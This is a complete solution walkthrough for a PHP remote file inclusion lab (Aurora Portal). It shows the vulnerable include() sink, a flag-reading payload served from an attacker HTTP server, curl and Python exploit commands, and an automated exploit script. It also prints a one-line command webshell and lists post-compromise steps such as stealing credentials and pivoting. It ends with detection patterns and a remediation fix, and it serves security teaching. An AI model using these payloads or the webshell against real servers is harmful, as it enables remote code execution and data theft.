# Writeup — Aegis Lab 01 · Remote File Inclusion (Aurora Portal)

> **Spoiler warning.** This document is the complete solution walkthrough. Try the lab first — the application itself contains progressive hints.

| Field | Value |
|---|---|
| Target | Aurora Portal (PHP 8.1+, no framework, no database) |
| Vulnerability | Remote File Inclusion (CWE-98, CWE-829) |
| Entry point | `GET /?widget=` |
| Secret location | `storage/flag.txt` (outside the `public/` document root) |
| Flag format | `FLAG{rfi_<32 hex characters>}` (generated at runtime) |
| Default URL | `http://127.0.0.1:8081` |

---

## 1. Summary

Aurora Portal's "remote widget loader" takes a widget URL from the `widget` query parameter. The only validation is a scheme check, after which the value is passed straight to `include()`:

```php
} elseif (preg_match('#^https?://#i', $widget) === 1) {
    $widgetSource = $widget;

    ob_start();
    include $widget;                        // allow_url_include=1
    $widgetOutput = (string) ob_get_clean();
}
```

The lab runs PHP with `allow_url_include=1` and `allow_url_fopen=1`, so `include()` downloads the remote file over HTTP and **executes it inside the Aurora PHP process**. An attacker hosts a file containing PHP code, points `widget` at it, and the output — here, the contents of `storage/flag.txt` read through the `FLAG_PATH` constant — is rendered in the widget card.

---

## 2. Reconnaissance

### 2.1 Map the application

```bash
curl -s http://127.0.0.1:8081/ | head -n 20
```

The landing page is a team portal with a single form: a GET form to `index.php` with one field, `widget`. Submitting it empty loads the local welcome widget (`widgets/welcome.php`). Submitting an `http(s)://` URL loads the "Rendered widget" card with the returned output.

### 2.2 Review the source (white-box)

Open `public/index.php`, `src/bootstrap.php` and `php.ini`. Key findings:

- `src/bootstrap.php` defines `APP_ROOT`, `STORAGE_DIR`, and **`FLAG_PATH = STORAGE_DIR . '/flag.txt'`** before any template is included.
- `display_errors` is `0` and `log_errors` is `1`, so PHP warnings never appear in HTTP responses.
- `$widget = trim((string) ($_GET['widget'] ?? ''));` is the only request input.
- Empty input → `include __DIR__ . '/widgets/welcome.php'` (safe, fixed path).
- Input matching `#^https?://#i` → `include $widget` (**vulnerable sink**, no host allow-list, no local-path check).
- Anything else → `400` with "Widget source must be an http(s) URL".
- `php.ini`, the run scripts, the Dockerfile CMD, and `tests/e2e.py` all enable `allow_url_include=1` and `allow_url_fopen=1`.
- The flag is written by `Flag::rotate()` to `storage/flag.txt`, outside the document root, and is not directly reachable over HTTP.

### 2.3 Probe the parameter

| Input | Result |
|---|---|
| (empty) | `200` — built-in welcome widget renders |
| `welcome` | `400` — "Widget source must be an http(s) URL" |
| `file:///etc/passwd` | `400` — scheme rejected before `include()` |
| `php://filter/...` | `400` — scheme rejected before `include()` |
| `http://127.0.0.1:9099/shell.txt` (no attacker server running) | `200`, widget card shows "returned no output"; PHP logs a failed include |
| `http://127.0.0.1:9099/shell.txt` (payload served) | `200`, widget card shows `PWNED:FLAG{rfi_…}:END` |

The scheme check blocks local wrappers such as `file://` and `php://`, but it treats every HTTP(S) host as trusted. That is all the room we need.

---

## 3. How remote inclusion works

Two `php.ini` directives must both be enabled for remote includes:

| Directive | Role |
|---|---|
| `allow_url_fopen` | Allows URL-aware stream wrappers (`http://`, `https://`, `ftp://`, …) for file functions such as `file_get_contents()` and `fopen()`. |
| `allow_url_include` | Additionally allows `include`, `include_once`, `require`, and `require_once` to use those URL wrappers. Requires `allow_url_fopen` to be enabled. |

When `include 'http://attacker/shell.txt'` runs, PHP's HTTP stream wrapper issues a GET request, downloads the response body, and feeds it to the PHP parser **as if it were a local file**. The HTTP `Content-Type` header is ignored, and so is the `.txt` extension — any response containing `<?php … ?>` is executed. The code runs in the context of the including script:

- Constants defined by `src/bootstrap.php` — including `FLAG_PATH` — are available.
- Functions, classes, and `$widget` itself are in scope.
- The code runs with the privileges of the PHP process (the `www-data` user inside the Docker image, the user running `php -S` locally).

> **Black-box note:** `FLAG_PATH` is a convenience for this white-box lab. In a real assessment you would not know the constant name; you would read common locations (`.env`, `config.php`, `/app/storage/flag.txt`, `../storage/flag.txt`), inspect `phpinfo()`/environment variables, or simply execute commands (`id`, `ls`, `cat`) through the same include.

---

## 4. Exploitation

### 4.1 The payload

A one-line PHP file is enough:

```php
<?php echo 'PWNED:' . @file_get_contents(FLAG_PATH) . ':END'; ?>
```

- `FLAG_PATH` is defined by the bootstrap and points at `storage/flag.txt`.
- `@` suppresses the warning if the file is missing (the payload then prints `PWNED::END`).
- The `PWNED:` / `:END` markers make the result easy to locate in the HTML response.
- The file is available in the repository at `solution/payload/shell.txt`.

### 4.2 Start an attacker HTTP server

Serve the payload folder on port `9099`:

```bash
python3 -m http.server 9099 --bind 127.0.0.1 --directory solution/payload
```

Verify it from another terminal:

```bash
curl -s http://127.0.0.1:9099/shell.txt
# <?php echo 'PWNED:' . @file_get_contents(FLAG_PATH) . ':END'; ?>
```

Any HTTP server works — Python's `http.server` is just the fastest option. The target fetches `http://127.0.0.1:9099/shell.txt` from *its own* network namespace, so on plain PHP both processes share the host loopback.

### 4.3 Browser

1. Open <http://127.0.0.1:8081/> and confirm the welcome widget renders.
2. Keep the attacker server running and open:

   ```text
   http://127.0.0.1:8081/?widget=http://127.0.0.1:9099/shell.txt
   ```

3. The "Rendered widget" card now displays the payload output, for example `PWNED:FLAG{rfi_<32 hex>}:END`.
4. Submit the flag at <http://127.0.0.1:8081/submit.php>.

### 4.4 curl

```bash
curl -s "http://127.0.0.1:8081/?widget=http://127.0.0.1:9099/shell.txt" \
  | grep -o 'FLAG{rfi_[0-9a-f]\{32\}}'
```

URL-encoded form (equivalent; PHP decodes the query value before the loader runs):

```bash
curl -s "http://127.0.0.1:8081/?widget=http%3A%2F%2F127.0.0.1%3A9099%2Fshell.txt"
```

Or let curl encode the value for you:

```bash
curl -sG "http://127.0.0.1:8081/" \
  --data-urlencode "widget=http://127.0.0.1:9099/shell.txt" \
  | grep -o 'FLAG{rfi_[0-9a-f]\{32\}}'
```

### 4.5 Docker variants

The container's `127.0.0.1` is the container itself, not your machine, so pick one of these:

**Attacker server on the host (Docker Desktop):**

```bash
python3 -m http.server 9099 --bind 127.0.0.1 --directory solution/payload
```

```text
http://127.0.0.1:8081/?widget=http://host.docker.internal:9099/shell.txt
```

**Bundled attacker container:**

```bash
docker compose --profile attacker up -d
```

```text
http://127.0.0.1:8081/?widget=http://attacker:9099/shell.txt
```

The `attacker` service runs `python -m http.server 9099 --bind 0.0.0.0 --directory /payload` with `./solution/payload` mounted read-only. The `web` container resolves `attacker` through the compose network. It is opt-in via `profiles: ["attacker"]`, so a plain `docker compose up` starts only the target.

### 4.6 Automated exploit

`solution/exploit.py` uses only the Python standard library. It starts an in-process `ThreadingHTTPServer` on `0.0.0.0` with an ephemeral port, serves the payload at `/shell.txt` as `text/plain` with `Cache-Control: no-store`, builds the target URL, requests it, extracts the flag from the `PWNED:…:END` marker, and optionally submits it:

```bash
python3 solution/exploit.py --url http://127.0.0.1:8081 --submit
```

```text
[*] Target  : http://127.0.0.1:8081
[*] Attacker: http://127.0.0.1:43127/shell.txt
[*] Request : /?widget=http://127.0.0.1:43127/shell.txt
[+] Flag recovered: FLAG{rfi_...}
[+] Submission : accepted
```

Against the Docker target from the host (Docker Desktop), tell the exploit which hostname the container should call back on:

```bash
python3 solution/exploit.py --callback-host host.docker.internal --submit
```

Useful flags:

| Flag | Effect |
|---|---|
| `--url URL` | Target base URL (default `http://127.0.0.1:8081`) |
| `--callback-host HOST` | Hostname the target uses to reach the attacker server (default `127.0.0.1`) |
| `--submit` | POST the recovered flag to `/submit.php` and check acceptance |
| `--json` | Emit a single JSON line with `flag`, `attacker_url`, `target_url`, `submitted` (used by the E2E test) |

The attacker server is shut down in a `finally` block, so the port is released even when the request fails.

### 4.7 Manual Python one-liner

With the attacker server already running on port 9099:

```python
import re, urllib.parse, urllib.request
widget = "http://127.0.0.1:9099/shell.txt"
body = urllib.request.urlopen(
    "http://127.0.0.1:8081/?widget=" + urllib.parse.quote(widget, safe="")
).read().decode()
print(re.search(r"FLAG\{rfi_[0-9a-f]{32}\}", body).group(0))
```

---

## 5. Why it works

1. **A syntactic check is not an authorization decision.** `^https?://` confirms the string is a URL; it says nothing about who controls the host or what the response contains. Every host on the internet — and every service on loopback — passes.
2. **`include` is a code-loading primitive.** With `allow_url_include=1`, PHP downloads the remote file and hands it to the parser. The remote server controls the code that runs on the target.
3. **The included file runs with full application context.** The bootstrap has already executed, so `FLAG_PATH` (and anything else defined at file scope) is available. The payload does not need to traverse directories or bypass a filter; it simply asks PHP for the flag file's contents.
4. **File metadata is irrelevant.** `python -m http.server` serves `.txt` as `text/plain`, but PHP includes it anyway. Only the presence of `<?php` tags matters.
5. **Output buffering exposes the result.** `ob_start()` / `ob_get_clean()` captures everything the remote code prints and places it in the widget card, giving a clean extraction channel.

### Real-world escalation

In this lab the payload reads a flag file, but the primitive is **arbitrary remote code execution** as the web server user. A real attacker would skip the flag and go straight for:

```php
<?php system($_GET['cmd']); ?>
```

or a full webshell, then:

- Run OS commands (`id`, `uname -a`, `env`, `cat /etc/passwd`) and enumerate the host.
- Read application secrets: `.env`, database configs, cloud instance credentials, SSH keys.
- Write files into the web root (persistence), modify templates, or pivot to internal services reachable from the server (including cloud metadata endpoints).
- Use the server as an initial foothold for lateral movement.

The lab's Docker image runs as non-root `www-data` and does not set `open_basedir`, so a real deployment should assume the entire application account is compromised the moment a single remote include succeeds.

---

## 6. `allow_url_include` — history and deprecation

| Version | What changed |
|---|---|
| PHP 4 / early PHP 5 | Remote includes were governed by `allow_url_fopen` alone. Attackers hosted PHP code in `.txt` files and pointed vulnerable `include($_GET[...])` / `include($_REQUEST[...])` parameters at them; large worms and botnets spread through popular PHP applications of the era. |
| PHP 5.2.0 | `allow_url_include` was introduced as a separate directive, **defaulting to `Off`**, so that allowing URL-aware file functions no longer automatically allowed URL includes. It requires `allow_url_fopen=On` as well. |
| PHP 7.4 | `allow_url_include` was **deprecated** (RFC: *Deprecations for PHP 7.4*). It remains functional and defaults to `Off`, but is a system-level (`INI_SYSTEM`) setting: it can only be changed in `php.ini` or server configuration, not with `ini_set()` at runtime. |
| PHP 8.x (incl. 8.5) | Still present and functional, still `Off` by default. Enabling it emits a startup deprecation notice on modern builds. The directive is a candidate for removal in a future major version. |

For this lab, `allow_url_include=1` and `allow_url_fopen=1` are set in `php.ini` **with explicit warning comments** and are also passed with `-d` in `scripts/run.sh`, `scripts/run.ps1`, the Dockerfile `CMD`, and `tests/e2e.py`, because PHP's built-in server does not automatically load the project's `php.ini`.

On PHP 8.5, enabling the directive produces:

```text
PHP Deprecated:  Directive 'allow_url_include' is deprecated in Unknown on line 0
```

The notice is written to the server log only. `display_errors=0` and `display_startup_errors=Off` keep it out of HTTP responses, so it does not interfere with the exploit or the tests.

---

## 7. Dynamic flag lifecycle

```text
first request / php scripts/reset.php
        │
        ▼
Flag::rotate()  ──  random_bytes(16) → 32 hex chars
        │
        ▼
storage/flag.txt  (plain text, outside web root, git-ignored)
        │
        ├── remote payload runs in-process → file_get_contents(FLAG_PATH) → PWNED:FLAG{...}:END
        │
        └── Flag::verify($candidate) → hash_equals(current, candidate)
```

- `php scripts/reset.php` rotates the flag; the old value becomes invalid immediately.
- Verification is constant-time (`hash_equals`), and the submit page never reveals the expected flag.
- The PHP server runs with `opcache.enable=0` so a rotation is visible on the very next request.
- The E2E test rotates the flag mid-run and proves that a stale flag is rejected while the new one is accepted.

---

## 8. Detection & logging ideas

If Aurora Portal were a real service, useful detection signals would include:

- Requests where `widget` contains a URL scheme: `http://`, `https://`, `http%3A%2F%2F`, `%3A%2F%2F`, or any non-`http(s)` wrapper (`file://`, `php://`, `data://`, `ftp://`).
- Outbound HTTP requests initiated by the PHP worker to unfamiliar hosts or ports — proxy logs, DNS logs, container egress telemetry, or network flow logs.
- PHP log lines such as `failed to open stream: HTTP request failed` or `URL file-access is disabled in the server configuration` — a burst of these from one client is a strong signal.
- New or modified files under the web root (webshell drop) and unexpected child processes spawned by `php-fpm`/`php -S` (if the attacker escalates to command execution).
- Correlating a `widget=http…` request with an inbound request to the attacker host at the same timestamp.

Example Sigma-style logic (pseudo):

```yaml
title: PHP RFI attempt via widget parameter
logsource: { category: webserver }
detection:
  selection:
    cs-uri-query|contains:
      - 'widget=http'
      - 'widget=https'
      - 'widget=ftp'
      - 'widget=file'
      - 'widget=php'
      - 'widget=data'
      - '%3a%2f%2f'
  condition: selection
```

In production, block the behaviour at the application layer first (see below); edge signatures are only a safety net because encoding and parser differences easily bypass string rules.

---

## 9. Remediation preview

Replace the URL parameter with a server-side allow-list of local templates. The request value becomes an array key, never a path:

```php
$widgets = [
    'welcome' => __DIR__ . '/widgets/welcome.php',
];

$slug = (string) ($_GET['widget'] ?? 'welcome');
$template = $widgets[$slug] ?? null;

if ($template === null || !is_file($template)) {
    http_response_code(400);
    $widgetError = 'Unknown widget. Available widgets: welcome.';
} else {
    ob_start();
    include $template;      // fixed, server-side path
    $widgetOutput = (string) ob_get_clean();
}
```

If remote widgets are a real product requirement, fetch them as **data** (allow-listed hosts, timeouts, size limits), validate the payload, and render escaped fields — never pass remote content to `include` or `eval`. And keep `allow_url_include=Off` in every environment.

See [`REMEDIATION.md`](REMEDIATION.md) for the full diff, the "remote widget as data" pattern, defence-in-depth controls, and regression test cases.

---

## 10. References

- CWE-98: Improper Control of Filename for Include/Require Statement in PHP Program ('PHP Remote File Inclusion')
- CWE-829: Inclusion of Functionality from Untrusted Control Sphere
- OWASP Top 10:2021 — A03 Injection, A08 Software and Data Integrity Failures
- OWASP — *File Inclusion* / *Testing for File Inclusion* (WSTG) and the *File Upload / Inclusion* prevention guidance
- PHP Manual — `include`, `allow_url_include`, `allow_url_fopen`, stream wrappers (`http://`, `https://`)
- PHP RFC — *Deprecations for PHP 7.4* (`allow_url_include`)
- PHP source tree — deprecation notice for `allow_url_include` at startup (PHP 8.3+ builds)
- PortSwigger Web Security Academy — File inclusion vulnerabilities (local and remote inclusion concepts)
